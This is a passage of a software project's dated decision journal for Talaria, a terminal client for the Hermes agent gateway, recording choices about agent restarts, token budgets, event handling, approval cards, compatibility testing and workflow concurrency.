the same call again in a fresh Hermes session, with the same brief and working folder and a note
that the folder holds the earlier attempt's work. A call gets at most three restarts, counted from
the journal so a killed and resumed run cannot exceed it. A restart needs budget room, is refused
once a stop was requested, and happens only when the sweep of the session's route found nothing
still running there. Otherwise the call fails with a reason that names the session and the folder.

**Rationale.** The agent's files survive an overflow; only its conversation is lost, so a restart
recovers most of the work. The count must survive a kill, and only the journal does. After an
overflow Hermes may start a turn of its own on the same route; a restart beside it would put two
agents in one folder.

**Rejected.** An in-memory counter. A new journal record type (the existing retry-finish record
carries it). Resetting the count on resume. Restarting regardless of what the sweep found.

**Revisit when.** Operators want a fresh set of restarts on an explicit resume, or Hermes offers a
call that pauses automation for a route.

## 2026-11-22 — A cut short agent keeps its result; a run with failed agents says so

**Decision.** An agent that Hermes stopped at a step cap is marked cut short and its reply is
kept. It is not failed and gets no continuation turn. The mark is a field on the completed journal
record, a hidden `cutShort` property on object and array replies, and a `cutShort()` function in
the script. A run whose script returned while at least one agent failed ends
`completed_with_failures`, exit code 0, with the failed and cut short agents listed before the
result. A resume replays it like a completed run.

**Rationale.** A reply written at the cap is usable, and the script and the reader must both be
able to see that it may be incomplete. A run that reports `completed` while an agent failed hides
the one fact the reader needs first. Exit code 0 keeps resume and replay identical to a completed
run.

**Rejected.** Failing a cut short agent. A continuation turn (it spends more steps nobody asked
for). A new journal record kind (older readers could not read the journal). A non-zero exit code
for a run with failed agents. Reusing `failed` for such a run (it loses the result).

**Revisit when.** Callers need an exit code that distinguishes a run with failed agents.

## 2026-11-22 — One list of Hermes events that are known but not drawn

**Decision.** `hermes-contract` holds the names of events Talaria receives on purpose and does not
draw (`agent.step`, `session.updated`, `session.tools_changed`, `request.cancel` and the
`subagent.` family). The session reducer and the workflow view both ask that list.

**Rationale.** The two handlers had drifted: one silenced `agent.step` by name and the other
logged it as an event type this build does not read, which reads like a contract mismatch.

**Rejected.** A second copy of the list in the workflow crate. Keeping it in `talaria-core`, which
the workflow crate would then have to reach into.

**Revisit when.** The generated contract gains a typed `agent.step`.

## 2026-11-22 — Call the multi-agent mode Hivecode

**Decision.** The mode that handles a plain prompt as a multi-agent workflow is named
Hivecode: the `/hivecode` command, the `--hivecode` flag, the status word, the notices, the
built-in workflow and the docs page. The earlier flag name `--ultracode` stays as an unlisted
alias so an existing launcher keeps starting. The earlier slash command is not kept. Release
notes, handoff documents and earlier journal entries keep the name they were written with.

**Rationale.** The earlier name is another product's name for a similar feature, and the user
asked for one of Talaria's own. A hidden flag alias costs one attribute and prevents a launch
failure; a hidden slash alias would show in the command menu, so it was left out. The rename was
done in one pass after every other change of the batch had merged, because it touches most
files the batch touched.

**Rejected.** Keeping both names (two words for one thing in notices and docs). Renaming the
`talaria-workflows` skill as well (the skill is installed into Hermes profiles; a second name
would strand existing installs and the setup check that compares them).

**Revisit when.** The unlisted flag alias can be removed once a tagged release has carried the
new name for one minor version.

## 2026-11-22 — A workflow's token budget is a ceiling, not an admission rule

**Decision.** The runner counts the usage agent sessions stream while they run. When counted
spend reaches the budget it admits no new agent and stops the running ones through the existing
cancel path. Each refused or stopped agent is journaled, the outcome is `budget_exhausted` (exit
code 4) whether or not the script catches the error, and a resumed run keeps its stored budget
unless a new one is given.

**Rationale.** A run with a budget of four million tokens spent nearly twenty million, because
the budget was read only when an agent started and usage was added only when a turn settled.
The agents it then refused left no record, and the run was reported as completed. A number the
operator sets as a limit must limit spending, and a run that stopped for its budget must say so
everywhere a run is listed.

**Rejected.** Refusing new agents only, and reporting the overshoot afterwards (the overshoot is
unbounded when agents start together). Estimating an agent's cost before it starts (there is
no basis for the estimate). Mapping the uncaught budget error to a failed run (it reads as a
script defect).

**Revisit when.** A provider streams no usage before a turn settles for a common model; the
runner then falls back to the admission check for that agent and journals the fact once, and a
per-agent limit may be needed.

## 2026-11-22 — Draw reasoning as one line per block by default

**Decision.** `[ui] reasoning` defaults to `collapsed`: each reasoning block is one row with its
line count and, when it streamed, its duration, and names the key that opens the transcript view
where the full text is. `/thinking full` and `reasoning = "full"` restore the earlier display. A
completed turn whose only output is reasoning is still drawn in full.

**Rationale.** One session held 93 reasoning blocks and about 440,000 characters, all written
into scrollback. Rows in the terminal's own scrollback cannot be folded later, so the quiet form
has to be chosen when the row is written. The transcript view already shows reasoning in full,
searchable, so no new viewer was needed.

**Rejected.** Hiding reasoning entirely (a turn that ends on reasoning alone would show nothing).
Asking Hermes not to send it (that setting also stops other frames Talaria draws). Expanding in
place (impossible once a row has left the live region).

**Revisit when.** Users ask for a third value that hides the row as well.

## 2026-11-22 — Keep the `/config` choice lists in Talaria, proved against the pinned Hermes

**Decision.** `/config` offers a chooser for every key with a closed set of values. The live
schema stays the base; a table in `talaria-core` adds the sets the schema lacks and replaces the
schema lists the runtime does not accept. `tools/contract-gen` extracts the same sets from the
pinned Hermes source into a committed `config-choices.json`, and a parity test compares the two
without needing a Hermes checkout. Settings proposed by the agent are checked by the same
function the chooser uses.

**Rationale.** The gateway's schema types only about two dozen keys as selects, its save route
does not validate values, and several of its lists differ from what the runtime reads. No
gateway method describes the closed sets of plain-text keys, so they cannot be fetched.

**Rejected.** Trusting the schema alone (most keys stay typed text, and three lists are wrong).
Reading the sets from the Hermes checkout at run time (a client must not depend on the gateway's
source being present). A second validation list for agent proposals (the two lists disagreed
within a day).

**Revisit when.** Hermes serves a schema with validated enumerations; the parity test fails when
a corrected list is fixed upstream, and that entry can then be dropped.

## 2026-11-22 — Reinstalling a changed workflow skill is a command, not a question

**Decision.** When the installed `talaria-workflows` skill differs from the copy Talaria
installed, Talaria says so in one notice that names `/hivecode reinstall`. No line the user
submits is read as an answer. The yes-or-no offer remains only for a skill that is missing.

**Rationale.** Hermes's background review rewrites skills it has used, and the rewritten text
changed how the agent behaved. The first fix asked "reinstall? [y/N]" and read the next
submitted line as the answer, which could take a "yes" the user meant for the agent's own
question. A missing skill cannot route a prompt, so that offer has no such collision.

**Rejected.** Reinstalling silently (it overwrites a file another program changed, without
consent). Locking the skill against Hermes's review from Talaria (the lock lives in Hermes's own
state; Talaria prints the command instead).

**Revisit when.** Hermes offers a marker inside a skill's own folder that exempts it from review.

## 2026-11-20 — Explain `--resume` in the long help

**Context.** `--resume` already selects a session, while the long help is silent about it.

**Decision.** Put the same sentence in two places: a documentation comment on the `resume` field (marked `verbatim_doc_comment` so the trailing period survives rendering), and one sentence at the end of the long help — "Resume a session by its identifier. `talaria -c` reopens the most recent session for this folder." — with no change to parsing.

**Revisit when.** The first-session commands in the guide change.

## 2026-11-19 — Withdraw `approval.cancelled` by prompt id, then by count

**Context.** `ApprovalCancelledPayload` (`gateway-contract.openrpc.json`, `ApprovalCancelledPayload`) is the broadcast from `session_lifecycle._announce_cancelled_gateway_approvals`. Its description says one frame is sent for pending approvals dropped by an interrupt, reap, or teardown, and that `cancelled_count` is the number of dropped entries while `request_ids` omits empty or missing ids, so the two can disagree. The reducer previously ignored the event, which left the card open and able to send a late `approval.respond`. No live recording of the event is in the tree. The pinned producer confirms that queue and its count. The live approval path sends a typed server request whose RPC envelope id is a separate value, and nothing here shows that a queue `request_id` is the same field as a legacy approval cell's `prompt_id`. Exact string equality is a compatibility rule, followed by the count fallback. `payload.session_id` names the session; a live broadcast leaves the envelope `session_id` empty. `stored_session_id` is a second identity and is not used to choose cards. An omitted or null `request_ids` is an empty list.

**Decision.** Deliver `approval.cancelled` to the foreground, retained, configure, or peek session named by `payload.session_id`, or by a non-empty envelope `session_id` when the payload id is empty. For the session that owns the cells:

1. Seal every open or answering approval whose `prompt_id` exactly equals an entry in `request_ids` (`Settled(Elsewhere)`, sealed). A later answer is refused and does not emit `approval.respond`.
2. When `cancelled_count` is greater than the number of approvals sealed in step 1, including when `request_ids` is empty, null, or omitted, seal every approval still open or answering in that same session.
3. Leave clarifications, already settled approvals, and every other session untouched. An event whose payload `session_id` differs from the session is ignored even if the envelope was delivered there.

`request.cancel` for a masked card is separate: every such event, including one for a retained session, emits `AppEffect::CancelRequest` so the prompt service drops the card and ignores the responder. A blank `session_id` on a masked request is not stored and is drawn as `session unknown`, and prompt card headers include the profile and, when the gateway host is not local, that host.

**Revisit when.** A live gateway shows `request_ids` are not prompt ids, or a withdrawal is always followed by `approval.settled` and the count rule withdraws a card the operator should still answer.

## 2026-11-16

### Runtime compatibility against a current Hermes

**Context.** A live compatibility pass used a gateway reporting `code_version` `0.23.1`, newer than the release used to generate the client's contract.

**Decision.**

1. Doctor - confirmed: the report identified the gateway as newer than the release the client was built for.
2. Turn - confirmed: the turn exited successfully and returned `pong`.
3. Waiting session - confirmed: an unanswered approval appeared in the fleet list with state `needs_you`.
4. Reasoning - confirmed: `/reasoning` displayed `Reasoning Settings`.
5. Background - refuted: the one-shot fleet list left the finished session's outcome null (#710).
6. Managed key - confirmed: Talaria showed `<key>: not saved. Hermes kept the previous value; an administrator or a package-managed install may control this setting.`
7. Reconnect - confirmed: the dropped link reattached, replayed events, and reported no duplicate or missing sequence entries.

**Costs and revisit conditions.** These observations cover one gateway release and the checks performed; repeat them when supported gateway behavior or the affected client paths change.

## 2026-11-15 — Add release proof gates and blank acceptance records

**Context.** Fixture replay and live compatibility each need a release gate,
and acceptance results need a place to be recorded by later operators.

**Decision.** Require separate sudo and secret replay gates and an operator
exact-pin live gate. The ordinary live gate accepts supported newer gateways.
Create seven empty acceptance records without claiming any results.

**Revisit when.** The replay fixtures or live compatibility requirements change.

## 2026-11-15 — Watch Hermes releases with bounded reports

**Context.** A newer release needs a reviewable pin update without repeated work.

**Decision.** Run the watcher at 07:23 UTC, away from the weekly contract
check. Exact issue titles and a remote branch check whose exit 2 means absent
guard repeated work. Report failures with the last 100 lines, capped at 50,000
characters.

**Revisit when.** Release discovery or the review workflow changes.

## 2026-11-15 — Update pin metadata and generated copies as one operation

**Context.** The compatibility table supplies the pin and tested range, while
Rust constants, vendor files, and generated documentation must agree with it.

**Decision.** Read the last local release entry before fetching, derive the Rust
pin constants from `compat::CURRENT`, and edit only the pin and tested cells as
text. Fetch only the contract and licence, regenerate through the existing
compatibility command, and restore all remembered outputs if an update fails.
Recording a newer tested release makes no network request and never moves the pin.

**Revisit when.** Generation adds an output that must join the snapshot, or a new
failure category needs a distinct operator remedy.

## 2026-11-15 — Record alerts after gate admission

**Context.** A dropped foreground alert could move the tracker's window and
suppress a later alert even though the shared gate did not move its window.

**Decision.** The caller records `last_alert` only after `AlertGate::admit`
returns the alert. Both two-second checks remain in place.

**Revisit when.** Alert admission or coordination between foreground and
background sources changes.

## 2026-11-15 — Return refused approval-note follow-ups

**Context.** Approval notes are submitted after the answer, and a refused
follow-up previously lost the note without offering it back.

**Decision.** Label the field `note (sent after the answer)` and offer a refused
follow-up to the composer while retaining it in a notice. A sent follow-up, a
lost reply, and a first composer refusal are not offered.

**Revisit when.** The approval or follow-up submission flow changes its handling
of notes or definitive outcomes.

## 2026-11-14

### Workflow width default

**Context.** The default workflow width is currently 1. A live shared-connection
series B sweep measured the free model at widths 1, 5, and 10, using profile
`fixture`. This measurement addresses agents within a workflow; a separate
observation checks two workflows at width 1.

**Decision.** The gateway reported
`gateway code_version=0.23.1 code_sha=3b421578588243f920886e6fe79a6faa87ea026e`.
The results stored `execution_mode` as `unknown`. The unchanged health rule is:

1. When `evidence` is not `live`, the record fails criterion 1 and the other criteria are not evaluated. When `evidence` is `live`, it also fails criterion 1 when `create_refused`, `admissions_unknown`, or `timeouts` is not 0, when `rpc_errors` is missing or is not an empty object, when `distinct_sessions` is not the width, or, for a series other than D, when `turns_failed` is not 0 or `turns_completed` is not width times repetitions.
2. Fail criterion 2 when the baseline `evidence` is not `live`, when `start_delay_ms.p95` is missing on the record or the baseline, or when the record's 95th-percentile start delay is greater than the baseline's plus 1000 milliseconds. For a series other than B, also fail when `provider.turn_requests_peak_min` is not the width. Series B does not apply that peak check. Do not add it back.
3. Fail criterion 3 when `foreground_errors` is not 0, when `foreground_rtt_ms.p95` is missing or greater than 50, or when `foreground_rtt_ms.max` is missing or greater than 250.
4. Fail criterion 4 when `resources.rss_mb.before` or `resources.rss_mb.after` is missing, when before is not above 0, or when the absolute change is more than 20 percent of before. A change of exactly 20 percent passes. Resident set size is the process memory figure the probe stores. The results test uses a before of 100.0: after 120.0 passes, and after 121.0 fails criterion 4.
5. For a series other than D, fail criterion 5 when `events.seq_repeats`, `events.seq_decreases`, or `events.unresolved_gaps` is not 0, or when `events.complete_per_admission` is not width times repetitions.
6. Criterion 6 applies only to series D and E. Fail it when `recovery.terminal_with_result` is not the turn count, or when `terminal_without_result`, `unknown`, or `unresolved` is not 0. For series E, also fail when `submit_after_detach_refused` is not true or `next_turn_ms` is missing. Series B does not apply criterion 6.
7. Criterion 7 applies only to series C. Fail it when `observations.tool_executions` is not the width, or when `turns_completed` is not the turn count, or when `turns_failed` is not 0. Series B does not apply criterion 7.

The live `B-shared-1` and `B-shared-5` records passed with no failed criteria.
The live `B-shared-10` record failed criterion 2; it completed 10 turns and
failed none. The contiguous healthy width N is **5**. Widths 2, 3, and 8 were
not measured; width 16 was above the operator's cap and was not measured.
The 2026-10-27 `B-shared-10` row completed 9 and failed 1, with health failures
1, 2, and 3. That day's loopback `A-shared-10` completed 30/30 and failed
criteria 2 and 3; series A was not re-run.

For the two-workflow observation, both commands printed detach lines:

```text
run 01M7EQW4JK64DXBPNCWGWYG0JY detached
run 01M7EQWKNH1W8G9SE18NZYG4S8 detached
```

The list immediately before the second start showed the first run `running`.
The list after the second start showed:

```text
01M7EQWKNH1W8G9SE18NZYG4S8  research  interrupted  agents 0/0  tokens -  money -  2026-11-15T04:36:44Z
01M7EQW4JK64DXBPNCWGWYG0JY  research  running  agents 0/1  tokens -  money -  2026-11-15T04:36:29Z
```

This screen fits none of the prescribed both-ran, waited, or refused labels.
Both runs were subsequently stopped. The paid provider was not measured. The
tool-probe anomaly was not measured.

**Costs and revisit conditions.** This is a free-model measurement on one
gateway, not evidence for paid providers or tool execution. Revisit the width
when a later measurement on the intended gateway changes the contiguous health
result, or when provider or tool behavior supplies new evidence.

## 2026-11-14 — Correct the fleet approval card clause

**Context.** The shared approval card describes Ctrl+C differently from its
behaviour in the fleet peek.

**Decision.** In list focus the card says `ctrl+c close`; in answer focus it
says `ctrl+c back to list`. A split suffix stays as `PromptStack` drew it. The
fleet peek keeps today's card, and fleet Ctrl+C behaviour does not change.

**Revisit when.** The fleet peek's card or Ctrl+C handling changes.

## 2026-11-14

### Apply theme colours to inline conversation text

**Context.** Inline user text and notices ignore a loaded theme file.

**Decision.** Use the user text and notice tokens, the error alert token for
error notices, and the reasoning label token for the thinking heading. Reserve
the user label, assistant label and system text names until the inline view draws
them. Keep inline backgrounds clear and leave the rewind overlay's empty
`NO_COLOR` exception unchanged.

**Revisit when.** The inline view draws a user label, an assistant label, or system text.

### Normalize null skin colours at connection boundaries

**Context.** A null colour from a YAML skin prevents generated contract types from
decoding the connection handshake before the skin reader can skip it.

**Decision.** Remove null entries only from the three skin colour maps before
decoding ready and describe payloads during connection; keep generated types and
other decode paths unchanged.

**Revisit when.** The upstream contract represents nullable colours or connection
and later skin refreshes adopt a shared compatibility policy.

### Redact recorder diagnostics without changing the frame log

**Context.** Derived debug output can expose credentials and substitution needles
that the recording header already hides.

**Decision.** Both recorder options and redactor use hand-written `Debug`: the
endpoint follows header redaction, ticket subprotocols are omitted, and every
pair, including short needles, prints as `<redacted> -> <placeholder>`. The frame
log page records that the format itself is unchanged.

**Revisit when.** The recorder's header redaction or diagnostic disclosure policy changes.

## 2026-11-14 — Name transcript and search in the workspace footer

**Context.** The footer names the checklist chord but not the transcript chord.

**Decision.** Add `Ctrl+O transcript, / search` in `ChecklistStyle.hint`, keeping
the existing hint. Draw the new row when both hint strings and one separator fit
the footer width and the sections plus the new row fit `max_live_height`.

**Costs and revisit conditions.** The width rule does not measure the checklist
line. Revisit when a later change needs the rule to read that line.

## 2026-11-14 — Lock withdrawal of an approval

**Context.** A test-only regression locks how a displayed approval is withdrawn.

**Decision.** `approval.settled` removes the approval from open prompts, while
`approval.cancelled`, even when its request ids name that approval, leaves it
open. This lock makes no product change.

**Revisit when.** The reducer starts reading `approval.cancelled`.

## 2026-11-14 — Record sudo and secret prompts with empty skip replies

**Context.** Prompt replay needs actual gateway requests and their parameters.
Successful model output alone cannot establish that a sudo or secret request
was delivered, and an operator's environment may prevent either request.

**Decision.** Keep `sudo-prompt` and `secret-prompt` explicitly selected recorder
scenarios. Answer each request with an empty value, require its recorded
parameters and a later completion, and replay the stored method and parameters.
Do not constrain the model's completion status. Missing requests exit with a
precondition diagnostic and leave no completed recording.

**Revisit when.** Hermes changes prompt parameters or skip semantics, or the
recorder gains a way to verify prompt preconditions without accessing secrets.

## 2026-11-14 — Live tests admit supported gateway versions

**Context.** The release used to generate Talaria's contract types remains pinned,
but ordinary live verification must also exercise newer supported Hermes
gateways. Requiring that gateway to run the pin's commit silently skips that
verification.

**Decision.** Live tests and fixture recording default to a shared Hermes 0.23.0
floor. `TALARIA_LIVE_EXACT=1` selects the unchanged pinned-commit check, and
`TALARIA_LIVE_REQUIRE=1` still turns skips into failures. Each live test reports
the gateway version and full commit. `TALARIA_LIVE_PROFILE` defaults to `fixture`
for live tests, smoke, and recording, while explicit tool profile flags win.
The application's profile default, doctor minimum, examples, generated contract,
and release gates stay outside this change.

**Revisit when.** A supported gateway fails the live contract or a feature needs
a newer Hermes release; update the relevant floor or feature requirement with
evidence, while retaining the distinction from the generated-contract pin.

## 2026-11-11 — Every decoded Hermes event this client ignores

**Context.** Talaria at commit ee5c4881 decodes 85 Hermes event names. The map is `crates/hermes-contract/src/events.rs` lines 181 to 264, plus `voice.interrupted` at line 165. A set session id that is neither open nor retained returns at `app.rs:8954`. A missing id returns at `app.rs:8986` when a session is open, and at `app.rs:8981` when none is. A decoded name with no earlier arm hits the silent catch-all at `crates/talaria-core/src/session/reducer.rs:523`. A wire name outside the 85 may draw one diagnostic at `reducer.rs:533` and is not a row. A workflow view that refuses a name at `crates/talaria-workflow/src/progress/live.rs:1108` does not handle it. The public page is `docs/hermes-signals.md`.

**Decision.** 46 of the 85 are handled. 2 are dropped before the reducer. 37 are ignored in the reducer. 46 + 2 + 37 = 85. `gateway.ready` is one of the 46. The handshake reads it at `crates/hermes-client/src/connect.rs:511`. Every bare `reducer.rs` line is `crates/talaria-core/src/session/reducer.rs`.

`session.reclaimed` is ignored. It cannot concern Talaria's sessions. The page section "Reclaimed session" carries the Hermes file and line. `approval.cancelled` is ignored because it cannot name an approval Talaria holds, and `approval.settled` is what removes a card. The page section "Cancelled approval" carries the Hermes file and line. The regression for a withdrawn approval is ACT-2. This entry does not add that test.

`tool.output_risk` has nothing to do. It is never delivered. The page section "Tool-output risk" carries the Hermes file and line. The reducer would ignore the name if a frame arrived.

The Mixture of Agents progress events are `moa.reference`, `moa.progress`, `moa.phase`, and `moa.aggregating`. Ignore them until someone asks for them. They are ignored in the reducer today. (Somebody asked: since 2026-12-28 they are [handled](#a-council-leaves-one-receipt-at-the-end-of-its-turn).)

`voice.interrupted` is already handled. `voice_event` maps it at `crates/talaria-app/src/voice.rs:329`, called from `voice_link` at `app.rs:16829`. It is not an ignored event.

`request.cancel` is handled. `link_event` turns it into `AppEffect::CancelRequest` at `app.rs:9004`. The match arm opens at `app.rs:9003`. `PromptService::on_request_cancel` is `crates/talaria-app/src/prompts.rs:148`. The silent arm starts at `reducer.rs:523` and names `request.cancel` at `reducer.rs:531`. That arm is not the handler. `request.cancel` is not an ignored event.

`billing.step_up.verification` reaches only a client that called the billing step-up method, which Talaria never calls, so it stays ignored. The page section "One event that stays ignored" carries that claim. `notice`, `session.resume_progress` and `free_tier.challenge` do not reach a session Talaria created and stay ignored. The page section "The three delivery paths" carries the Hermes file and line: an older-server emit does not reach a session Talaria created, and a broadcast frame session id is the empty string.

These five are ignored in the reducer at commit ee5c4881. The page names the unit that changes each one. This entry does not describe that code as present in this tree. `notification.show` and `notification.clear` are SIG-1. `connection.request` is SIG-7. `agent.print` is SIG-8. `review.summary` is SIG-9.

These 23 are ignored in the reducer. No unit in this set changes them. This decision does not state whether they reach a session Talaria created: `bot_relay.outbox.pending`, `browser.controller.cancel`, `browser.controller.command`, `browser.progress`, `display.install.done`, `display.install.log`, `display.lease`, `display.status`, `message.reaction`, `onboarding.ended`, `pane.reveal`, `pet.changed`, `pet.generate.progress`, `pet.hatch.progress`, `preview.close`, `preview.open`, `preview.restart.complete`, `preview.restart.progress`, `projects.changed`, `reaction`, `setup.ready`, `tip.show`, `wake.detected`.

`open_requests` is not an event. The page records which replies carry it.

**Rationale.** The two broadcasts cannot name a session or an approval Talaria holds, so they are dropped before the reducer. A decoded name with no arm is a recorded ignore. The catch-all stays silent until an issue names that event.

**Rejected.** Drawing `session.reclaimed` or `approval.cancelled`. Treating `tool.output_risk` as a signal that arrives. Listing `request.cancel` or `voice.interrupted` as ignored. Filling the catch-all for a name no issue has named.

**Revisit when.** Someone asks for the Mixture of Agents progress events, or SIG-1, SIG-7, SIG-8, or SIG-9 has merged and this entry should say that name is no longer ignored.

## 2026-11-11

### Pin Hermes v0.23.0 or later, on stock Hermes

**Decision.** Talaria pins Hermes v0.23.0 or later and aims for the latest release. It must work with stock Hermes and asks nothing of upstream unless that cannot be avoided.

**Rationale.** On 2026-11-11 the operator's words were "we certainly want v0.23.0 or later, lets do what is needed to be able to use the latest release". On the same day the words were "Agree, we don't want to request any updates to hermes if we can avoid it... we want talaria working with stock hermes, not a patched version." The checked-in pin file still records tag v0.22.4. This entry does not change that file, and it does not name a tag newer than v0.23.0.

**Rejected.** Pinning Hermes v0.22.7. Depending on a patched Hermes.

**Revisit when.** Stock Hermes cannot provide something Talaria needs, so asking upstream cannot be avoided.

### Talaria stays in step with Hermes

**Decision.** Talaria and Hermes are coupled, so Talaria signals a new Hermes release, updates itself automatically where it can, and publishes which release of each matches.

**Rationale.** On 2026-11-11, beside accepting the floor below, the operator's words were "Default, but something about this seems inflexible as well. Can we not signal that there is a new version of hermes? Maybe somehow automatically update talaria based on hermes updates. I don't know, we are missing something in the talaria ecosystem that keeps talaria in sync with hermes. They are, at least currently, coupled and we should try to keep talaria working with the latest and maybe considering some sort of release making table. Such that anyone using it knows what release of each match."

**Rejected.** A fixed pin with no signal, no automatic update, and no published table of which release of each matches.

**Revisit when.** Talaria and Hermes are no longer coupled.

### A live test accepts any supported gateway

**Decision.** A live test accepts any supported gateway and records its version. The release run also includes one pass against a gateway at exactly the pinned release. The operator provides that gateway. Supported means the floor in the next entry.

**Rationale.** On 2026-11-11 the operator's words were "can you consider adjusting that test rule to something better. That seems a bit inflexable". A gateway that runs a build ahead of any release tag cannot match an exact commit. Today `live_skip_reason` in `crates/hermes-contract/src/pinned.rs` skips unless the gateway's code identity matches the pinned commit.

**Rejected.** Skipping every live test unless the gateway is exactly the pinned commit.

**Revisit when.** The release run drops the one pass at the pinned release, or a live test must refuse a gateway that meets the floor.

### The oldest supported Hermes release is v0.23.0

**Decision.** The oldest supported Hermes release is v0.23.0.

**Rationale.** On 2026-11-11, on the question "oldest supported gateway v0.23.0", the operator's words were "Default". That answer accepts this floor.

**Rejected.** Treating Hermes v0.22.7 as the oldest supported release. The same day's pin words, "v0.23.0 or later", reject v0.22.7 as the pin target.

**Revisit when.** The operator names a different oldest supported release.

### The operator and agent crews dogfood Talaria

**Decision.** The operator and agent crews both dogfood Talaria on Talaria's own releases.

**Rationale.** On 2026-11-11 the operator's words were "probably both should dogfood." Keep both "probably" and "should" whenever you quote that sentence. Both means the operator, by hand, and agent crews driving Talaria seats. This entry does not say that use has already happened.

**Rejected.** Only the operator dogfooding. Only agent crews dogfooding.

**Revisit when.** A Talaria release is no longer built by using Talaria.

### Old Herdr support is removed in v0.9.1

**Decision.** Old Herdr support is removed in v0.9.1. Until that release, the old reporter is left as it is.

**Rationale.** On 2026-11-11, on the question "remove old Herdr support in v0.9.1", the operator's words were "Default". That answer is yes. v0.9.1 is the later release. The old reporter stays as it is until then.

**Rejected.** Removing the old reporter in Talaria v0.9.0. Changing the old reporter before v0.9.1.

**Revisit when.** Talaria v0.9.1 is being cut, to confirm the removal is still that old reporter.

### The fleet approval card footer is corrected

**Decision.** The fleet approval card's footer is corrected. What Ctrl+C does in the fleet view does not change.

**Rationale.** On 2026-11-11, on the fleet approval card, the operator's words were "Default". That answer corrects the footer text. The key keeps the behavior it has.

**Rejected.** Making Ctrl+C in the fleet view deny the approval and stop the turn.

**Revisit when.** The fleet view's Ctrl+C handling is replaced. A footer correction does not wait on that replacement.

### A plan viewer and a full-duplex voice helper stay unstarted

**Decision.** A plan viewer and a full-duplex voice helper are filed as studies in v0.9.1, and neither study is started.

**Rationale.** On 2026-11-11, on the question "plan viewer and full-duplex voice", the operator's words were "Default". That answer files both as studies in v0.9.1 and starts neither.

**Rejected.** Starting the plan viewer in Talaria v0.9.0. Starting the full-duplex voice helper in Talaria v0.9.0. Dropping the plan viewer. Dropping the voice helper.

**Revisit when.** A study's written answer says to start that subject.

### A theme chosen with /theme use persists in a later release

**Decision.** A theme chosen with `/theme use <id>` persists across launches. That persistence is built in a later release. This entry does not name the release.

**Rationale.** On 2026-11-11 the operator's words included "Yes to theme". In `crates/talaria-app/src/appearance.rs`, the `["use", id]` arm sets `session_file` to that id, and the `["use"]` arm sets `session_file` to none. `docs/themes.md` says these commands never write configuration or Hermes files. The paragraph in this journal dated 2026-09-04 records persistence for `/theme select` and Enter. Leave that paragraph where it is. It is a different command.

**Rejected.** Leaving `/theme use <id>` as a choice that ends when the process ends.

**Revisit when.** The later release that saves a `/theme use <id>` choice across launches is started.

### A workflow runs more than one agent at once

**Decision.** A workflow should run more than one agent at once by default, and more than one workflow should be able to run at the same time. The operator's words were "Wouldn't we want more than 1 in both cases?" The first number, how many agents one workflow runs at once, comes from a measurement. For the second, how many workflows run at the same time, that measurement records what Talaria does today, and this release sets no number. This ruling does not adopt the ten simultaneous agents in `docs/workflows/staffing.md`. `DEFAULT_MAX_IN_FLIGHT` in `crates/talaria-workflow/src/staffing/table.rs` stays 1 until the measurement is recorded. The 2026-10-28 entry "Workflow concurrency default proposed, awaiting the operator" stays in this file as the proposal it was.

**Rationale.** On 2026-11-11 the operator's words were "Yes to theme, I don't understand the concurrency question. A workflow by default can have more than one age. Is this about how many workflows at a time? Wouldn't we want more than 1 in both cases?" The settled word for "age" is agent. Both cases are in that question: agents in one workflow, and workflows at the same time. The 2026-10-28 entry proposed a default of 1 because a live measurement at width 10 missed a health rule.

**Rejected.** Adopting ten from the staffing guide without a measurement. Setting, in this release, a number of workflows that run at the same time. Leaving the 2026-10-28 proposal unanswered.

**Revisit when.** The measurement records how many agents one workflow runs at once, and it records what Talaria does today for how many workflows run at the same time. A later release may set that second number. This release does not.

### A note typed on Allow is kept

**Decision.** A note typed on an Allow answer is kept and labelled `note (sent after the answer)`.

**Rationale.** This is the settled ruling of 2026-11-11. The note stays on the Allow answer, and the label says it was sent after that answer.

**Rejected.** Dropping the note from an Allow answer. Sending that note before the Allow answer.

**Revisit when.** Allow stops taking a note, or the note is sent before the answer.

### What Talaria will not build

**Decision.** Talaria will not build a client-side approval classifier or reviewer agent, a second checkpoint store, any key that spends money, in-process plugin panes, inline images, pinning an unreleased Hermes build, mouse capture by default, or public share links.

**Rationale.** Hermes owns approval policy, so a classifier or reviewer agent in the client would be a second judge. Hermes keeps the checkpoints a session rolls back to, so a second store in the client would drift from that. A key that spends money is refused, because spending one keystroke away is not a Talaria command. In-process plugin panes would run unsandboxed code in a client that can approve actions across a fleet view. Inline images need graphics-protocol work and were ranked below the fleet gaps. The claim that inline images exist only in Hermes v0.23.0 is not the reason, because the floor recorded above is v0.23.0. The pin is a published release, so an unreleased build is not a pin target. Architecture decision record 0009, decision 4, says "Mouse capture is off by default so the terminal's own selection, copy and search work." A public share link would publish session content from a public client. The plan viewer and the full-duplex voice helper are the studies above. They are outside this list.

**Rejected.** Building any item named in the decision.

**Revisit when.** For the classifier, a spending key, and in-process plugin panes, revisit only when the reason in this entry no longer holds. For inline images, an unreleased pin, mouse capture, and public share links, revisit when new evidence contradicts the reason written here.

## 2026-11-13

### A long turn stays working

**Context.** The newer Herdr reads a status record to show people and other agents
what a terminal is doing, and a lead agent waits on a seat until it stops working;
a turn that delegates to sub-agents can run for many minutes with nothing printed.

**Decision.** Talaria reports `working` for the whole of a running turn, including
while it waits on sub-agents, and never reports another state to avoid another
tool's stall alert.

**Costs and revisit conditions.** A watcher cannot tell a long healthy turn from a
stuck one by the state alone, because no progress value is sent in this release;
revisit when the status record gains a way to say that a program is waiting on
helpers, or when operators report stall alerts caused by this.

### Done, and the old Herdr reporter

**Context.** Talaria now reports to two generations of Herdr, the status record for
the newer one and `herdr pane report-agent` for the old one; a lead that waits on a
seat reads the state after the turn has ended.

**Decision.** `done` means the last turn ended normally and no need is open; it
stays until the next turn starts or the session changes, and typing does not change
it. The old reporter, `PaneState` and `PaneReport` are left exactly as they are in
this release, and `[herdr] report_state` switches both reporters.

**Costs and revisit conditions.** The two reporters can show different words for
the same moment, because the old one has no `done`; revisit when old Herdr support
is removed, which the operator has decided for a later release.

## 2026-11-11 — A Hermes sync pull request is reviewed like any other

